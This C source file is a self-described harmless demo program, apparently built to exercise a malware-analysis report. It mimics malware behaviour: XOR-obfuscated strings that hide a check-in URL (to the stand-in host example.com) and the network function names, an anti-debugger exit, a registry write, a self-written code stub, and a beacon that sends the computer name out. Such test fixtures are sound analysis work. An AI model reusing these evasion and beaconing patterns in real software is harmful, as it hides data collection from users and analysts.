// A harmless program for the demo page. It uses the API groups that a report shows: the host, the registry, files,
// memory, threads and the network. The host name and the names of the network functions are decoded at run time, so a
// static string search does not find them.
//
// Built without a CRT or SDK; ../build.sh builds it.

typedef void *HANDLE;
typedef unsigned long DWORD;
typedef unsigned char BYTE;

#define IMPORT __declspec(dllimport)
IMPORT int __stdcall GetComputerNameA(char *, DWORD *);
IMPORT int __stdcall IsDebuggerPresent(void);
IMPORT HANDLE __stdcall CreateMutexA(void *, int, const char *);
IMPORT DWORD __stdcall GetLastError(void);
IMPORT DWORD __stdcall GetTempPathA(DWORD, char *);
IMPORT HANDLE __stdcall CreateFileA(const char *, DWORD, DWORD, void *, DWORD, DWORD, HANDLE);
IMPORT int __stdcall WriteFile(HANDLE, const void *, DWORD, DWORD *, void *);
IMPORT int __stdcall CloseHandle(HANDLE);
IMPORT HANDLE __stdcall LoadLibraryA(const char *);
IMPORT void *__stdcall GetProcAddress(HANDLE, const char *);
IMPORT void *__stdcall VirtualAlloc(void *, __SIZE_TYPE__, DWORD, DWORD);
IMPORT int __stdcall VirtualProtect(void *, __SIZE_TYPE__, DWORD, DWORD *);
IMPORT HANDLE __stdcall CreateThread(void *, __SIZE_TYPE__, void *, void *, DWORD, DWORD *);
IMPORT DWORD __stdcall WaitForSingleObject(HANDLE, DWORD);
IMPORT void __stdcall ExitProcess(DWORD);
IMPORT int __stdcall GetUserNameA(char *, DWORD *);
IMPORT long __stdcall RegCreateKeyExA(HANDLE, const char *, DWORD, char *, DWORD, DWORD, void *, HANDLE *, DWORD *);
IMPORT long __stdcall RegSetValueExA(HANDLE, const char *, DWORD, DWORD, const void *, DWORD);
IMPORT long __stdcall RegCloseKey(HANDLE);
IMPORT int __cdecl wsprintfA(char *, const char *, ...);

#define HKEY_CURRENT_USER ((HANDLE)(__INTPTR_TYPE__)(int)0x80000001)
#define KEY_ALL_ACCESS 0xF003F
#define REG_SZ 1
#define GENERIC_WRITE 0x40000000
#define CREATE_ALWAYS 2
#define ERROR_ALREADY_EXISTS 183
#define MEM_COMMIT_RESERVE 0x3000
#define PAGE_READWRITE 4
#define PAGE_EXECUTE_READ 0x20
#define INFINITE 0xFFFFFFFF
#define KEY 0x5A

typedef HANDLE(__stdcall *InternetOpen)(const char *, DWORD, const char *, const char *, DWORD);
typedef HANDLE(__stdcall *InternetOpenUrl)(HANDLE, const char *, const char *, DWORD, DWORD, __SIZE_TYPE__);
typedef int(__stdcall *InternetReadFile)(HANDLE, void *, DWORD, DWORD *);

static char computer[64], user[64];

// Each string is XORed with KEY.
static BYTE wininet[] = {0x2D, 0x33, 0x34, 0x33, 0x34, 0x3F, 0x2E, 0x74, 0x3E, 0x36, 0x36, 0x5A};
static BYTE open[] = {0x13, 0x34, 0x2E, 0x3F, 0x28, 0x34, 0x3F, 0x2E, 0x15, 0x2A, 0x3F, 0x34, 0x1B, 0x5A};
static BYTE open_url[] = {0x13, 0x34, 0x2E, 0x3F, 0x28, 0x34, 0x3F, 0x2E, 0x15,
                          0x2A, 0x3F, 0x34, 0x0F, 0x28, 0x36, 0x1B, 0x5A};
static BYTE read_file[] = {0x13, 0x34, 0x2E, 0x3F, 0x28, 0x34, 0x3F, 0x2E, 0x08,
                           0x3F, 0x3B, 0x3E, 0x1C, 0x33, 0x36, 0x3F, 0x5A};
static BYTE url[] = {0x32, 0x2E, 0x2E, 0x2A, 0x60, 0x75, 0x75, 0x3F, 0x22, 0x3B, 0x37, 0x2A, 0x36, 0x3F, 0x74, 0x39, 0x35,
                     0x37, 0x75, 0x39, 0x32, 0x3F, 0x39, 0x31, 0x33, 0x34, 0x65, 0x33, 0x3E, 0x67, 0x7F, 0x29, 0x5A};

static const char *decode(BYTE *text) {
    BYTE *p = text;
    do {
        *p ^= KEY;
    } while (*p++);
    return (const char *)text;
}

static DWORD __stdcall check_in(void *unused) {
    char address[256];
    BYTE response[64];
    DWORD size;
    HANDLE library = LoadLibraryA(decode(wininet));
    InternetOpen internet_open = (InternetOpen)GetProcAddress(library, decode(open));
    InternetOpenUrl internet_open_url = (InternetOpenUrl)GetProcAddress(library, decode(open_url));
    InternetReadFile internet_read_file = (InternetReadFile)GetProcAddress(library, decode(read_file));
    wsprintfA(address, decode(url), computer);
    HANDLE session = internet_open("speakeasy-tour/1.0", 0, 0, 0, 0);
    HANDLE request = internet_open_url(session, address, 0, 0, 0, 0);
    internet_read_file(request, response, sizeof(response), &size);
    return 0;
}

void __stdcall start(void) {
    char path[320], line[256];
    DWORD size = sizeof(computer), written, old;
    HANDLE key;

    CreateMutexA(0, 0, "speakeasy-tour");
    if (GetLastError() == ERROR_ALREADY_EXISTS || IsDebuggerPresent()) ExitProcess(1);
    GetComputerNameA(computer, &size);
    size = sizeof(user);
    GetUserNameA(user, &size);

    RegCreateKeyExA(HKEY_CURRENT_USER, "Software\\SpeakeasyTour", 0, 0, 0, KEY_ALL_ACCESS, 0, &key, 0);
    RegSetValueExA(key, "LastUser", 0, REG_SZ, user, size);
    RegCloseKey(key);

    size = GetTempPathA(256, path);
    wsprintfA(path + size, "tour.txt");
    size = wsprintfA(line, "hello %s from %s\r\n", user, computer);
    HANDLE file = CreateFileA(path, GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0);
    WriteFile(file, line, size, &written, 0);
    CloseHandle(file);

    // Code that the program writes itself: mov eax, 42; ret
    BYTE *code = VirtualAlloc(0, 4096, MEM_COMMIT_RESERVE, PAGE_READWRITE);
    code[0] = 0xB8, code[1] = 42, code[2] = 0, code[3] = 0, code[4] = 0, code[5] = 0xC3;
    VirtualProtect(code, 4096, PAGE_EXECUTE_READ, &old);
    int answer = ((int (*)(void))code)();

    WaitForSingleObject(CreateThread(0, 0, check_in, 0, 0, 0), INFINITE);
    ExitProcess(answer);
}
